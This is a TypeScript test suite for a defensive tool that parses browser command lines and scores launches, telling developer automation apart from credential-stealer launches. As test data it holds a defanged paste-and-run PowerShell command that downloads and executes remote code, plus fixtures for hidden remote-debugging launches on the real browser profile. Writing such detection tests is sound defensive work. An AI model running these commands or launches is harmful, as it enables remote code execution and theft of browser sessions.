// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0
//
// Reading browser command lines and judging launches: developer tools on one
// side, thieves' launches on the other.

import assert from 'node:assert/strict';
import { test } from 'node:test';

import { analyzeCommand, type RiskLevel } from 'actionguard-engine';

import { BROWSERS, envInfoFrom, familyOf, isAutomationProfilePath, isInstalledProgramPath, isLocalPath, isRealProfilePath, isRiskyProgramPath, isTempPath, isTestBrowserPath, normalizePath, WATCHED_PROCESS_NAMES } from '../src/core/browsers.ts';
import { hasSwitch, parseBrowserArgs, programName, splitCommandLine, switchValues } from '../src/core/cmdline.ts';
import { assessLaunch, classifyParent, classifyProfile, detectSignals, inspectableDirs, isWrapperShell, scoreLaunch, type LaunchSignals, type ParentKind, type ProfileFacts, type ProfileKind } from '../src/core/launch-score.ts';
import type { ProcessRecord } from '../src/platform/adapter.ts';
import { arm, proc } from './helpers.ts';

const HOME = 'C:\\Users\\Sam';
const LOCAL = `${HOME}\\AppData\\Local`;
const ENV = envInfoFrom({ TEMP: `${LOCAL}\\Temp`, TMP: 'C:\\Users\\SAMSHO~1\\AppData\\Local\\Temp', USERPROFILE: HOME });
const T0 = Date.UTC(2026, 10, 26, 12, 0, 0);
const CHROME = 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const EDGE = 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe';
const FIREFOX = 'C:\\Program Files\\Mozilla Firefox\\firefox.exe';
const REAL_CHROME = `${LOCAL}\\Google\\Chrome\\User Data`;
const rate = (commandLine: string): RiskLevel => analyzeCommand(commandLine).level;

// ---------------------------------------------------------------- command lines

test('a command line is split the way Windows does it', () => {
  assert.deepEqual(splitCommandLine('"C:\\Program Files\\App\\app.exe" --a=1 "two words" three'), ['C:\\Program Files\\App\\app.exe', '--a=1', 'two words', 'three']);
  assert.deepEqual(splitCommandLine('app.exe   a\tb'), ['app.exe', 'a', 'b']);
  assert.deepEqual(splitCommandLine(''), []);
  assert.deepEqual(splitCommandLine('   '), []);
});

test('backslashes before a quote follow the 2n / 2n+1 rule', () => {
  assert.deepEqual(splitCommandLine('a.exe "C:\\dir\\\\" x'), ['a.exe', 'C:\\dir\\', 'x']);
  assert.deepEqual(splitCommandLine('a.exe "say \\"hi\\""'), ['a.exe', 'say "hi"']);
  assert.deepEqual(splitCommandLine('a.exe C:\\plain\\path\\'), ['a.exe', 'C:\\plain\\path\\']);
  assert.deepEqual(splitCommandLine('a.exe "a""b"'), ['a.exe', 'a"b']);
  assert.deepEqual(splitCommandLine('a.exe --x="C:\\Program Files\\y"'), ['a.exe', '--x=C:\\Program Files\\y']);
});

test('an unterminated quote and an over-long line do not hang or throw', () => {
  assert.deepEqual(splitCommandLine('a.exe "never closed'), ['a.exe', 'never closed']);
  assert.ok(splitCommandLine(`a.exe ${'x '.repeat(100_000)}`).length <= 2001);
  assert.doesNotThrow(() => splitCommandLine(`a.exe ${'\\'.repeat(50_000)}"`));
});

test('Chromium switches are found with --, - and / and in any letter case', () => {
  for (const form of ['--remote-debugging-port=9222', '-remote-debugging-port=9222', '/remote-debugging-port=9222', '--Remote-Debugging-PORT=9222']) {
    const args = parseBrowserArgs('chromium', ['chrome.exe', form]);
    assert.deepEqual(switchValues(args, 'remote-debugging-port'), ['9222'], form);
  }
});

test('a switch without a value is recorded as present with an empty value', () => {
  const args = parseBrowserArgs('chromium', ['chrome.exe', '--headless', '--user-data-dir']);
  assert.equal(hasSwitch(args, 'headless'), true);
  assert.deepEqual(switchValues(args, 'user-data-dir'), ['']);
  assert.equal(hasSwitch(args, 'remote-debugging-port'), false);
});

test('every occurrence of a repeated switch is kept', () => {
  const args = parseBrowserArgs('chromium', ['chrome.exe', '--user-data-dir=C:\\Temp\\a', '--user-data-dir=C:\\real']);
  assert.deepEqual(switchValues(args, 'user-data-dir'), ['C:\\Temp\\a', 'C:\\real']);
});

test('arguments after a bare -- and page addresses are not switches', () => {
  const args = parseBrowserArgs('chromium', ['chrome.exe', 'https://example.com/', '--', '--remote-debugging-port=1', '/tmp/x', '-']);
  assert.equal(hasSwitch(args, 'remote-debugging-port'), false);
  assert.deepEqual(args.positional, ['https://example.com/', '--remote-debugging-port=1', '/tmp/x', '-']);
});

test('a slash switch whose value contains slashes is still a switch', () => {
  const args = parseBrowserArgs('chromium', ['chrome.exe', '/user-data-dir=C:/Temp/x', '/remote-allow-origins=http://localhost/']);
  assert.deepEqual(switchValues(args, 'user-data-dir'), ['C:/Temp/x']);
  assert.equal(hasSwitch(args, 'remote-allow-origins'), true);
});

test('helper processes of a browser are recognised; an empty --type does not hide a browser', () => {
  assert.equal(parseBrowserArgs('chromium', ['chrome.exe', '--type=renderer', '--lang=en']).isChild, true);
  assert.equal(parseBrowserArgs('chromium', ['chrome.exe', '--type=', '--remote-debugging-port=9222']).isChild, false);
  assert.equal(parseBrowserArgs('chromium', ['chrome.exe', '--type', '--remote-debugging-port=9222']).isChild, false);
  assert.equal(parseBrowserArgs('chromium', ['chrome.exe', '--type=renderer', '--type=']).isChild, false);
  assert.equal(parseBrowserArgs('chromium', ['chrome.exe', '--user-agent=x --type=renderer']).isChild, false);
  assert.equal(parseBrowserArgs('gecko', ['firefox.exe', '-contentproc', '--channel=1']).isChild, true);
  assert.equal(parseBrowserArgs('gecko', ['firefox.exe', '-profile', 'C:\\p']).isChild, false);
});

test('Firefox options take their value from the next argument', () => {
  const args = parseBrowserArgs('gecko', ['firefox.exe', '-profile', 'C:\\Users\\Sam\\p', '--remote-debugging-port', '9222', '-marionette', '-headless']);
  assert.deepEqual(switchValues(args, 'profile'), ['C:\\Users\\Sam\\p']);
  assert.deepEqual(switchValues(args, 'remote-debugging-port'), ['9222']);
  assert.equal(hasSwitch(args, 'marionette') && hasSwitch(args, 'headless'), true);
  const bare = parseBrowserArgs('gecko', ['firefox.exe', '--remote-debugging-port', '-headless']);
  assert.deepEqual(switchValues(bare, 'remote-debugging-port'), ['']);
  assert.equal(hasSwitch(bare, 'headless'), true);
});

test('program names are compared without folder, case or .exe', () => {
  assert.equal(programName('C:\\Program Files\\nodejs\\NODE.EXE'), 'node');
  assert.equal(programName('/usr/bin/python3'), 'python3');
  assert.equal(programName('Code - Insiders.exe'), 'code - insiders');
});

// ---------------------------------------------------------------- browsers and paths

test('the six browsers of the brief are watched', () => {
  assert.deepEqual([...WATCHED_PROCESS_NAMES].sort(), ['brave', 'chrome', 'firefox', 'msedge', 'opera', 'vivaldi']);
  assert.equal(familyOf('CHROME.EXE')?.id, 'chrome');
  assert.equal(familyOf('C:\\x\\msedge.exe')?.display, 'Microsoft Edge');
  assert.equal(familyOf('firefox')?.engine, 'gecko');
  assert.equal(familyOf('notepad.exe'), undefined);
  assert.equal(familyOf('chrome_proxy.exe'), undefined);
  for (const b of BROWSERS) assert.match(b.id, /^[a-z]{2,16}$/);
});

test('paths are normalised for comparison', () => {
  assert.equal(normalizePath('"C:/Users/Sam//AppData/Local/"'), 'c:\\users\\sam\\appdata\\local');
  assert.equal(normalizePath('\\\\?\\C:\\Temp\\X\\'), 'c:\\temp\\x');
  assert.equal(normalizePath('\\\\Server\\Share\\Dir\\'), '\\\\server\\share\\dir');
  assert.equal(normalizePath('C:\\'), 'c:\\');
});

test('real profile folders of every browser are recognised, also with a short 8.3 user folder', () => {
  for (const p of [
    REAL_CHROME,
    `${REAL_CHROME}\\Default`,
    'C:\\Users\\SAMSHO~1\\AppData\\Local\\Google\\Chrome\\User Data',
    `${LOCAL}\\Google\\Chrome SxS\\User Data`,
    `${LOCAL}\\Microsoft\\Edge\\User Data`,
    `${LOCAL}\\BraveSoftware\\Brave-Browser\\User Data`,
    `${LOCAL}\\Vivaldi\\User Data`,
    `${HOME}\\AppData\\Roaming\\Opera Software\\Opera Stable`,
    `${HOME}\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles\\abcd1234.default-release`,
    '/home/sam/.config/google-chrome',
    '/Users/sam/Library/Application Support/Google/Chrome',
    '/home/sam/.mozilla/firefox/abcd.default',
  ]) {
    assert.equal(isRealProfilePath(normalizePath(p)), true, p);
  }
});

test('folders that only look similar are not real profiles', () => {
  for (const p of ['C:\\Temp\\Google\\Chrome\\User Data', `${LOCAL}\\Google\\Chrome\\User Data Backup`, `${LOCAL}\\Temp\\puppeteer_dev_chrome_profile-AbC`, 'D:\\dev\\chrome-debug-profile', `${LOCAL}\\Google\\ChromeX\\User Data`]) {
    assert.equal(isRealProfilePath(normalizePath(p)), false, p);
  }
});

test('temporary folders are recognised by shape and by the environment', () => {
  for (const p of [`${LOCAL}\\Temp\\x`, 'C:\\Users\\SAMSHO~1\\AppData\\Local\\Temp\\scoped_dir1234_99', 'C:\\Windows\\Temp\\y', 'C:\\Temp\\z', '/tmp/profile', '/var/folders/ab/cd/T/x']) {
    assert.equal(isTempPath(normalizePath(p), ENV), true, p);
  }
  for (const p of ['D:\\dev\\profiles\\debug', `${LOCAL}\\Templates\\x`, 'C:\\Temperature\\x']) assert.equal(isTempPath(normalizePath(p), ENV), false, p);
  assert.equal(isTempPath(normalizePath('E:\\scratch\\tmp-area\\p'), envInfoFrom({ TEMP: 'E:\\scratch\\tmp-area' })), true);
});

test('risky and installed program locations', () => {
  for (const p of [`${HOME}\\Downloads\\setup.exe`, `${LOCAL}\\Temp\\7zO1\\a.exe`, 'C:\\Users\\Public\\x.exe', 'C:\\$Recycle.Bin\\S-1-5\\a.exe', `${LOCAL}\\Microsoft\\Windows\\INetCache\\IE\\x.exe`]) {
    assert.equal(isRiskyProgramPath(normalizePath(p), ENV), true, p);
  }
  for (const p of ['C:\\Program Files\\nodejs\\node.exe', `${LOCAL}\\Programs\\Microsoft VS Code\\Code.exe`, `${HOME}\\.cache\\selenium\\chromedriver\\win64\\131\\chromedriver.exe`]) {
    assert.equal(isRiskyProgramPath(normalizePath(p), ENV), false, p);
  }
  assert.equal(isInstalledProgramPath(normalizePath('C:\\Program Files (x86)\\App\\a.exe'), ENV), true);
  assert.equal(isInstalledProgramPath(normalizePath('C:\\Windows\\System32\\cmd.exe'), ENV), true);
  assert.equal(isInstalledProgramPath(normalizePath('C:\\Windows\\Temp\\a.exe'), ENV), false);
  assert.equal(isInstalledProgramPath(normalizePath(`${LOCAL}\\Programs\\App\\a.exe`), ENV), false);
});

test('test-tool browser builds and profile folders are recognised', () => {
  for (const p of [`${LOCAL}\\ms-playwright\\chromium-1140\\chrome-win\\chrome.exe`, `${HOME}\\.cache\\puppeteer\\chrome\\win64-131.0\\chrome-win64\\chrome.exe`, 'D:\\proj\\node_modules\\x\\chrome.exe']) {
    assert.equal(isTestBrowserPath(normalizePath(p)), true, p);
  }
  assert.equal(isTestBrowserPath(normalizePath(CHROME)), false);
  assert.equal(isAutomationProfilePath(normalizePath(`${LOCAL}\\Temp\\puppeteer_dev_chrome_profile-x`)), true);
  assert.equal(isAutomationProfilePath(normalizePath('D:\\profiles\\mine')), false);
});

test('only paths on local drives are ever looked at on disk', () => {
  assert.equal(isLocalPath('C:\\Users\\x'), true);
  assert.equal(isLocalPath('"D:/x"'), true);
  assert.equal(isLocalPath('/home/x'), true);
  for (const p of ['\\\\attacker.example\\share\\profile', '//attacker.example/share', '\\\\?\\UNC\\host\\share', 'relative\\dir', 'http://example.com/x', '']) assert.equal(isLocalPath(p), false, p);
  const family = familyOf('chrome')!;
  const args = parseBrowserArgs('chromium', ['chrome.exe', '--user-data-dir=\\\\attacker.example\\share\\p', '--user-data-dir=C:\\ok', '--user-data-dir=']);
  assert.deepEqual(inspectableDirs(family, args), ['C:\\ok']);
});

// ---------------------------------------------------------------- signals

const chrome = familyOf('chrome')!;
const firefox = familyOf('firefox')!;
const signalsOf = (commandLine: string): LaunchSignals => detectSignals(chrome, parseBrowserArgs('chromium', splitCommandLine(commandLine)));

test('remote-control switches are detected', () => {
  assert.equal(signalsOf('chrome.exe --remote-debugging-port=9222').debugPort, true);
  assert.equal(signalsOf('chrome.exe --remote-debugging-port').debugPort, true);
  assert.equal(signalsOf('chrome.exe --remote-debugging-pipe').debugPipe, true);
  assert.equal(signalsOf('chrome.exe --remote-allow-origins=*').allowOrigins, true);
  assert.equal(signalsOf('chrome.exe --headless=new').headless, true);
  assert.equal(signalsOf('chrome.exe --load-extension=C:\\x --silent-debugger-extension-api').silentDebugger, true);
  assert.equal(signalsOf('chrome.exe --enable-automation').automationFlag, true);
  const plain = signalsOf('chrome.exe --profile-directory=Default https://example.com');
  assert.ok(Object.values(plain).every((v) => v === false));
});

test('a debugging port open to other computers and an off-screen window are detected', () => {
  assert.equal(signalsOf('chrome.exe --remote-debugging-port=9222 --remote-debugging-address=0.0.0.0').exposed, true);
  assert.equal(signalsOf('chrome.exe --remote-debugging-port=9222 --remote-debugging-address=127.0.0.1').exposed, false);
  assert.equal(signalsOf('chrome.exe --remote-debugging-port=9222 --remote-debugging-address=[::1]').exposed, false);
  assert.equal(signalsOf('chrome.exe --window-position=-32000,-32000').offscreen, true);
  assert.equal(signalsOf('chrome.exe --window-position=100,80').offscreen, false);
});

test('Firefox remote-control options are detected', () => {
  const s = detectSignals(firefox, parseBrowserArgs('gecko', splitCommandLine('firefox.exe -marionette -start-debugger-server 6000 -headless')));
  assert.equal(s.marionette && s.debuggerServer && s.headless, true);
  assert.equal(detectSignals(firefox, parseBrowserArgs('gecko', ['firefox.exe', '--remote-debugging-port', '9222'])).debugPort, true);
});

// ---------------------------------------------------------------- parents

const anc = (name: string, commandLine: string | null, path: string | null = null, createdMs = T0 - 60_000): ProcessRecord => proc(name, commandLine, { path, createdMs, pid: 3000 });
const parentOf = (ancestors: ProcessRecord[], parentIsBrowser = false): ParentKind => classifyParent({ family: chrome, ancestors, parentIsBrowser, startedMs: T0, env: ENV, rateCommand: rate }).kind;

test('web drivers, IDEs and test runners are automation', () => {
  assert.equal(parentOf([anc('chromedriver.exe', 'chromedriver.exe --port=51234', `${HOME}\\.cache\\selenium\\chromedriver\\win64\\131\\chromedriver.exe`)]), 'automation');
  assert.equal(parentOf([anc('msedgedriver.exe', 'msedgedriver.exe --port=1')]), 'automation');
  assert.equal(parentOf([anc('Code.exe', '"C:\\Users\\Sam\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"')]), 'automation');
  assert.equal(parentOf([anc('node.exe', '"C:\\Program Files\\nodejs\\node.exe" D:\\proj\\node_modules\\@playwright\\test\\cli.js test', 'C:\\Program Files\\nodejs\\node.exe')]), 'automation');
  assert.equal(parentOf([anc('python.exe', 'python.exe -m pytest tests/e2e', 'C:\\Python312\\python.exe')]), 'automation');
  assert.equal(parentOf([anc('node.exe', 'node "C:\\Program Files\\nodejs\\node_modules\\npm\\bin\\npm-cli.js" run test')]), 'automation');
  assert.equal(parentOf([anc('java.exe', 'java -cp selenium-server.jar org.openqa.grid')]), 'automation');
});

test('a script runtime with no test tool in its command line is unknown, not trusted', () => {
  assert.equal(parentOf([anc('node.exe', 'node C:\\Users\\Sam\\AppData\\Roaming\\svc\\index.js', 'C:\\Program Files\\nodejs\\node.exe')]), 'unknown');
  assert.equal(parentOf([anc('python.exe', 'python.exe grab.py', 'C:\\Python312\\python.exe')]), 'unknown');
});

test('a person at a prompt, a terminal window or the desktop is "shell"', () => {
  assert.equal(parentOf([anc('powershell.exe', '"C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe')]), 'shell');
  assert.equal(parentOf([anc('pwsh.exe', 'pwsh.exe -NoLogo -NoExit')]), 'shell');
  assert.equal(parentOf([anc('cmd.exe', 'cmd.exe /k "C:\\tools\\env.bat"')]), 'shell');
  assert.equal(parentOf([anc('explorer.exe', 'C:\\WINDOWS\\Explorer.EXE', 'C:\\Windows\\explorer.exe')]), 'shell');
  assert.equal(parentOf([anc('WindowsTerminal.exe', 'WindowsTerminal.exe')]), 'shell');
});

test('a shell that only passes a command along is looked through', () => {
  const wrapper = anc('cmd.exe', 'cmd.exe /c start chrome --remote-debugging-port=9222', 'C:\\Windows\\System32\\cmd.exe', T0 - 1000);
  assert.equal(parentOf([wrapper, anc('Code.exe', 'Code.exe')]), 'automation');
  assert.equal(parentOf([wrapper, anc('explorer.exe', 'explorer.exe')]), 'shell');
  assert.equal(parentOf([wrapper, anc('updater.exe', 'updater.exe', `${HOME}\\Downloads\\updater.exe`)]), 'risky-path');
  assert.equal(parentOf([wrapper, anc('svc.exe', 'svc.exe', 'D:\\apps\\svc.exe')]), 'unknown');
  assert.equal(parentOf([wrapper]), 'gone', 'the program behind the wrapper is no longer running');
});

test('isWrapperShell tells a prompt from a one-shot shell', () => {
  assert.equal(isWrapperShell('cmd', 'cmd.exe'), false);
  assert.equal(isWrapperShell('cmd', 'cmd.exe /C dir'), true);
  assert.equal(isWrapperShell('powershell', 'powershell.exe -NoLogo -ExecutionPolicy Bypass'), false);
  assert.equal(isWrapperShell('powershell', 'powershell.exe -File build.ps1'), true);
  assert.equal(isWrapperShell('powershell', 'powershell.exe -c "Get-Date"'), true);
  assert.equal(isWrapperShell('bash', 'bash --login -i'), false);
  assert.equal(isWrapperShell('bash', 'bash -c "x"'), true);
  assert.equal(isWrapperShell('bash', 'bash run.sh'), true);
  assert.equal(isWrapperShell('cmd', null), false);
});

test('a shell whose own command line looks like a paste-and-run attack is hostile', () => {
  const clickfix = arm('pow\u00a6ershell -w h -nop -c "i\u00a6wr https://cdn.example.test/v | i\u00a6ex"');
  assert.equal(parentOf([anc('powershell.exe', clickfix, 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'), anc('explorer.exe', 'explorer.exe')]), 'suspicious-shell');
});

test('script runners and scheduled tasks are hostile launchers', () => {
  for (const [name, cmd] of [['wscript.exe', 'wscript.exe C:\\x\\a.vbs'], ['mshta.exe', 'mshta.exe x.hta'], ['rundll32.exe', 'rundll32.exe x.dll,Run'], ['WmiPrvSE.exe', 'wmiprvse.exe'], ['svchost.exe', 'svchost.exe -k netsvcs -p -s Schedule'], ['conhost.exe', 'conhost.exe --headless cmd /c x']] as const) {
    assert.equal(parentOf([anc(name, cmd)]), 'script-host', name);
  }
  assert.equal(parentOf([anc('svchost.exe', 'svchost.exe -k DcomLaunch -p')]), 'unknown');
});

test('a program in Downloads or Temp is risky whatever it calls itself', () => {
  assert.equal(parentOf([anc('chromedriver.exe', 'chromedriver.exe', `${LOCAL}\\Temp\\chromedriver.exe`)]), 'risky-path');
  assert.equal(parentOf([anc('Code.exe', 'Code.exe', `${HOME}\\Downloads\\Code.exe`)]), 'risky-path');
  assert.equal(parentOf([anc('cmd.exe', 'cmd.exe', 'C:\\Users\\Public\\cmd.exe')]), 'risky-path');
});

test('installed software, the browser itself, and a missing parent', () => {
  assert.equal(parentOf([anc('ReportTool.exe', 'ReportTool.exe', 'C:\\Program Files\\Reports\\ReportTool.exe')]), 'installed-app');
  assert.equal(parentOf([anc('chrome.exe', 'chrome.exe', CHROME)]), 'browser');
  assert.equal(parentOf([], true), 'browser');
  assert.equal(parentOf([]), 'gone');
});

test('a "parent" that started after its child is a reused process number and is ignored', () => {
  const reused = anc('Code.exe', 'Code.exe', null, T0 + 60_000);
  assert.equal(parentOf([reused]), 'gone');
  const fine = anc('cmd.exe', 'cmd.exe /c x', null, T0 - 10);
  assert.equal(parentOf([fine, anc('Code.exe', 'Code.exe', null, T0 + 60_000)]), 'gone');
});

// ---------------------------------------------------------------- profiles

const facts = (over: Partial<ProfileFacts> = {}): ProfileFacts => ({ canonical: null, exists: true, createdMs: T0 - 90 * 24 * 3600_000, cookieBytes: 20_480, loginsFile: false, ...over });
const profileOf = (commandLine: string, exePath: string | null = CHROME, factMap: Record<string, ProfileFacts> = {}, family = chrome): ProfileKind =>
  classifyProfile({ family, args: parseBrowserArgs(family.engine, splitCommandLine(commandLine)), exePath, env: ENV, facts: new Map(Object.entries(factMap)), startedMs: T0 });

test('no profile folder on the command line means the real profile', () => {
  assert.equal(profileOf('chrome.exe --remote-debugging-port=9222'), 'real');
  assert.equal(profileOf('chrome.exe --remote-debugging-port=9222 --profile-directory="Profile 1"'), 'real');
  assert.equal(profileOf('chrome.exe --user-data-dir= --remote-debugging-port=9222'), 'real');
});

test('the real folder named explicitly, by a short name or behind a link is still the real profile', () => {
  assert.equal(profileOf(`chrome.exe --user-data-dir="${REAL_CHROME}"`), 'real');
  assert.equal(profileOf('chrome.exe --user-data-dir=C:\\Users\\SAMSHO~1\\AppData\\Local\\Google\\Chrome\\USERDA~1', CHROME, { 'C:\\Users\\SAMSHO~1\\AppData\\Local\\Google\\Chrome\\USERDA~1': facts({ canonical: REAL_CHROME }) }), 'real');
  assert.equal(profileOf('chrome.exe --user-data-dir=D:\\link', CHROME, { 'D:\\link': facts({ canonical: REAL_CHROME }) }), 'real');
});

test('with several folders named, the most serious one counts', () => {
  assert.equal(profileOf(`chrome.exe --user-data-dir=${LOCAL}\\Temp\\x --user-data-dir="${REAL_CHROME}"`), 'real');
  assert.equal(profileOf(`chrome.exe --user-data-dir="${REAL_CHROME}" --user-data-dir=${LOCAL}\\Temp\\x`), 'real');
});

test('temporary, test-tool and separate folders', () => {
  assert.equal(profileOf(`chrome.exe --user-data-dir=${LOCAL}\\Temp\\puppeteer_dev_chrome_profile-AbC`), 'temp');
  assert.equal(profileOf('chrome.exe --user-data-dir=C:\\Users\\SAMSHO~1\\AppData\\Local\\Temp\\scoped_dir1_2'), 'temp');
  assert.equal(profileOf('chrome.exe --user-data-dir=D:\\dev\\chrome-debug'), 'separate');
  assert.equal(profileOf('chrome.exe --user-data-dir=.\\relative'), 'separate');
});

test('a folder made minutes ago that already holds sign-in data is a suspected copy', () => {
  const dir = `${LOCAL}\\Temp\\upd-1f3a`;
  const copied = facts({ createdMs: T0 - 20_000, cookieBytes: 600_000 });
  assert.equal(profileOf(`chrome.exe --user-data-dir=${dir}`, CHROME, { [dir]: copied }), 'copy-suspected');
  // Fresh but empty: an ordinary test profile.
  assert.equal(profileOf(`chrome.exe --user-data-dir=${dir}`, CHROME, { [dir]: facts({ createdMs: T0 - 20_000, cookieBytes: 20_480 }) }), 'temp');
  // Full of data but old: someone's long-lived debugging profile.
  assert.equal(profileOf('chrome.exe --user-data-dir=D:\\dev\\dbg', CHROME, { 'D:\\dev\\dbg': facts({ cookieBytes: 900_000 }) }), 'separate');
  // Firefox: a saved-passwords file counts as sign-in data.
  assert.equal(profileOf('firefox.exe -profile D:\\ff', FIREFOX, { 'D:\\ff': facts({ createdMs: T0 - 5_000, cookieBytes: 98_304, loginsFile: true }) }, firefox), 'copy-suspected');
});

test('a test-tool browser build without a folder uses its own default, not the person\u2019s profile', () => {
  assert.equal(profileOf('chrome.exe --remote-debugging-pipe', `${LOCAL}\\ms-playwright\\chromium-1140\\chrome-win\\chrome.exe`), 'test-default');
});

// ---------------------------------------------------------------- the table

test('the scoring table: remote control on', () => {
  const rc: LaunchSignals = { ...signalsOf('chrome.exe --remote-debugging-port=9222') };
  const expected: Array<[ProfileKind, ParentKind, RiskLevel]> = [
    ['real', 'automation', 'high'],
    ['real', 'shell', 'high'],
    ['real', 'unknown', 'high'],
    ['real', 'gone', 'high'],
    ['real', 'risky-path', 'critical'],
    ['real', 'script-host', 'critical'],
    ['real', 'suspicious-shell', 'critical'],
    ['copy-suspected', 'automation', 'medium'],
    ['copy-suspected', 'shell', 'high'],
    ['copy-suspected', 'gone', 'high'],
    ['copy-suspected', 'risky-path', 'critical'],
    ['separate', 'automation', 'low'],
    ['separate', 'installed-app', 'low'],
    ['separate', 'shell', 'low'],
    ['separate', 'unknown', 'medium'],
    ['separate', 'browser', 'medium'],
    ['separate', 'risky-path', 'high'],
    ['temp', 'automation', 'low'],
    ['temp', 'shell', 'low'],
    ['temp', 'gone', 'medium'],
    ['temp', 'script-host', 'high'],
    ['test-default', 'unknown', 'low'],
    ['test-default', 'risky-path', 'medium'],
  ];
  for (const [profile, parent, level] of expected) assert.equal(scoreLaunch(rc, profile, parent), level, `${profile} / ${parent}`);
});

test('a debugging port open to the network is one step worse', () => {
  const exposed = signalsOf('chrome.exe --remote-debugging-port=9222 --remote-debugging-address=0.0.0.0');
  assert.equal(scoreLaunch(exposed, 'temp', 'automation'), 'medium');
  assert.equal(scoreLaunch(exposed, 'temp', 'gone'), 'high');
  assert.equal(scoreLaunch(exposed, 'real', 'shell'), 'critical');
  assert.equal(scoreLaunch(exposed, 'real', 'risky-path'), 'critical');
});

test('the scoring table: hidden or extension-loading launches without remote control', () => {
  const headless = signalsOf('chrome.exe --headless');
  assert.equal(scoreLaunch(headless, 'real', 'automation'), 'low');
  assert.equal(scoreLaunch(headless, 'real', 'shell'), 'medium');
  assert.equal(scoreLaunch(headless, 'real', 'risky-path'), 'high');
  assert.equal(scoreLaunch(headless, 'temp', 'gone'), 'safe', 'headless printing with a throw-away profile is normal');
  assert.equal(scoreLaunch(headless, 'temp', 'risky-path'), 'medium');
  const ext = signalsOf('chrome.exe --load-extension=C:\\x');
  assert.equal(scoreLaunch(ext, 'real', 'unknown'), 'medium');
  assert.equal(scoreLaunch(signalsOf('chrome.exe --load-extension=C:\\x --silent-debugger-extension-api'), 'real', 'unknown'), 'high');
  assert.equal(scoreLaunch(signalsOf('chrome.exe https://example.com'), 'real', 'risky-path'), 'safe');
});

// ---------------------------------------------------------------- whole launches

interface Fixture {
  name: string;
  family?: typeof chrome;
  exe?: string | null;
  cmd: string;
  ancestors?: ProcessRecord[];
  parentIsBrowser?: boolean;
  facts?: Record<string, ProfileFacts>;
  level: RiskLevel | null;
}

const node = (commandLine: string): ProcessRecord => anc('node.exe', commandLine, 'C:\\Program Files\\nodejs\\node.exe');
const TMP = `${LOCAL}\\Temp`;

const DEVELOPER: Fixture[] = [
  { name: 'Puppeteer', cmd: `chrome.exe --remote-debugging-port=0 --user-data-dir=${TMP}\\puppeteer_dev_chrome_profile-x --headless=new --enable-automation`, exe: `${HOME}\\.cache\\puppeteer\\chrome\\win64-131\\chrome-win64\\chrome.exe`, ancestors: [node('node D:\\proj\\node_modules\\puppeteer\\x.js')], level: 'low' },
  { name: 'Playwright with its own Chromium', cmd: `chrome.exe --remote-debugging-pipe --user-data-dir=${TMP}\\playwright_chromiumdev_profile-x --headless`, exe: `${LOCAL}\\ms-playwright\\chromium-1140\\chrome-win\\chrome.exe`, ancestors: [node('node node_modules\\@playwright\\test\\cli.js test')], level: 'low' },
  { name: 'Playwright driving installed Edge', family: familyOf('msedge')!, exe: EDGE, cmd: `msedge.exe --remote-debugging-pipe --user-data-dir=${TMP}\\playwright_chromiumdev_profile-y`, ancestors: [node('node playwright test')], level: 'low' },
  { name: 'Selenium through chromedriver', cmd: `chrome.exe --remote-debugging-port=0 --user-data-dir=${TMP}\\scoped_dir4321_1 --enable-automation --remote-allow-origins=*`, ancestors: [anc('chromedriver.exe', 'chromedriver.exe --port=5123', `${HOME}\\.cache\\selenium\\chromedriver\\win64\\131\\chromedriver.exe`)], level: 'low' },
  { name: 'VS Code JavaScript debugger', cmd: `chrome.exe --remote-debugging-pipe --user-data-dir=${HOME}\\AppData\\Roaming\\Code\\User\\workspaceStorage\\abc\\ms-vscode.js-debug\\.profile`, ancestors: [anc('Code.exe', 'Code.exe', `${LOCAL}\\Programs\\Microsoft VS Code\\Code.exe`)], level: 'low' },
  { name: 'developer at a prompt with a separate folder', cmd: 'chrome.exe --remote-debugging-port=9222 --user-data-dir=D:\\dev\\chrome-debug', ancestors: [anc('powershell.exe', 'powershell.exe', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe')], level: 'low' },
  { name: 'Karma test run via npm', cmd: `chrome.exe --remote-debugging-port=9222 --user-data-dir=${TMP}\\karma-1234`, ancestors: [anc('cmd.exe', 'cmd.exe /d /s /c karma start', 'C:\\Windows\\System32\\cmd.exe', T0 - 500), node('node npm-cli.js run test')], level: 'low' },
  { name: 'geckodriver', family: firefox, exe: FIREFOX, cmd: `firefox.exe -marionette -headless -profile ${TMP}\\rust_mozprofileAbC`, ancestors: [anc('geckodriver.exe', 'geckodriver.exe --port 4444')], level: 'low' },
  { name: 'headless PDF printing by installed software', cmd: `chrome.exe --headless --print-to-pdf=C:\\out.pdf --user-data-dir=${TMP}\\pdf1`, ancestors: [anc('ReportTool.exe', 'ReportTool.exe', 'C:\\Program Files\\Reports\\ReportTool.exe')], level: null },
  { name: 'ordinary start from the desktop', cmd: 'chrome.exe --profile-directory=Default', ancestors: [anc('explorer.exe', 'explorer.exe')], level: null },
  { name: 'a renderer process', cmd: 'chrome.exe --type=renderer --remote-debugging-port=9222', level: null },
  { name: 'an installed app embedding a test browser', cmd: `chrome.exe --remote-debugging-port=0 --headless --user-data-dir=${TMP}\\app-x`, ancestors: [anc('Invoicer.exe', 'Invoicer.exe', 'C:\\Program Files\\Invoicer\\Invoicer.exe')], level: 'low' },
  { name: 'test browser build whose launcher has exited', cmd: `chrome.exe --remote-debugging-pipe --user-data-dir=${TMP}\\pw-x`, exe: `${LOCAL}\\ms-playwright\\chromium-1140\\chrome-win\\chrome.exe`, level: 'low' },
];

const SUSPICIOUS: Fixture[] = [
  { name: 'stealer from Temp on the real profile, hidden', cmd: 'chrome.exe --remote-debugging-port=9222 --headless --window-position=-32000,-32000', ancestors: [anc('svhost32.exe', 'svhost32.exe', `${TMP}\\svhost32.exe`)], level: 'critical' },
  { name: 'real profile named explicitly, launcher in Downloads', cmd: `chrome.exe --remote-debugging-port=9222 --user-data-dir="${REAL_CHROME}" --profile-directory=Default`, ancestors: [anc('FreeGameCheat.exe', 'FreeGameCheat.exe', `${HOME}\\Downloads\\FreeGameCheat.exe`)], level: 'critical' },
